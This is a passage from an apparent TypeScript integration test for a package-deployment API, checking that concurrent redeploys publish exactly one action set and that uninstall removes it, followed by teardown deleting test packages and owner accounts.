    const made = await json('/v1/cortex', { ...asB, method: 'POST', body: JSON.stringify({ manifest: raceManifest('1.0.0', 'zero'), libs: { [LIB]: 'window.r = 0;' } }) });
    assert(made.status === 201, `install ${made.status}: ${JSON.stringify(made.body).slice(0, 300)}`);
    const on = await json(`/v1/cortex/${RACE_ENC}/activate`, { ...asB, method: 'POST' });
    assert(on.status === 200, `activate ${on.status}: ${JSON.stringify(on.body).slice(0, 200)}`);
    const [one, two] = await Promise.all([
        json(`/v1/cortex/${RACE_ENC}`, { ...asB, method: 'PUT', body: JSON.stringify({ manifest: raceManifest('1.1.0', 'one'), libs: { [LIB]: 'window.r = 1;' } }) }),
        json(`/v1/cortex/${RACE_ENC}`, { ...asB, method: 'PUT', body: JSON.stringify({ manifest: raceManifest('1.2.0', 'two'), libs: { [LIB]: 'window.r = 2;' } }) }),
    ]);
    assert(one.status === 200 && two.status === 200, `both redeploys: ${one.status} ${two.status} ${JSON.stringify([one.body, two.body]).slice(0, 300)}`);
    const detail = await json(`/v1/cortex/${RACE_ENC}`, asB);
    const recorded: string[] = detail.body.data?.activation_artifacts?.actionIds ?? [];
    const published: string[] = [];
    for (const a of ['zero', 'one', 'two']) {
        const id = `cortex-${raceName}-${a}`;
        if ((await publishedUnder(raceName, id)).length) published.push(id);
    }
    assert(published.length === 1 && sameJson(published, recorded), `published ${JSON.stringify(published)}, recorded ${JSON.stringify(recorded)}`);
    const del = await json(`/v1/cortex/${RACE_ENC}`, { ...asB, method: 'DELETE' });
    assert(del.status === 200, `uninstall ${del.status}`);
    const left: string[] = [];
    for (const a of ['zero', 'one', 'two']) left.push(...await publishedUnder(raceName, `cortex-${raceName}-${a}`));
    assert(left.length === 0, `the uninstall left actions published: ${JSON.stringify(left)}`);
});

console.log('\nCleanup');
await json(`/v1/cortex/${STRAY_ENC}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${encodeURIComponent(zipStrayName)}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${RACE_ENC}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${encodeURIComponent(restOwn)}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${LIVE_ENC}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${encodeURIComponent(inlineOwn)}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/cortex/${VICTIM_ENC}`, { method: 'DELETE', headers: { Authorization: `Bearer ${A.ownerToken}` } });
await json(`/v1/cortex/${encodeURIComponent(ownName)}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });
await json(`/v1/owners/${A.owner}`, { method: 'DELETE', headers: { Authorization: `Bearer ${A.ownerToken}` } });
await json(`/v1/owners/${B.owner}`, { method: 'DELETE', headers: { Authorization: `Bearer ${B.ownerToken}` } });

finish();
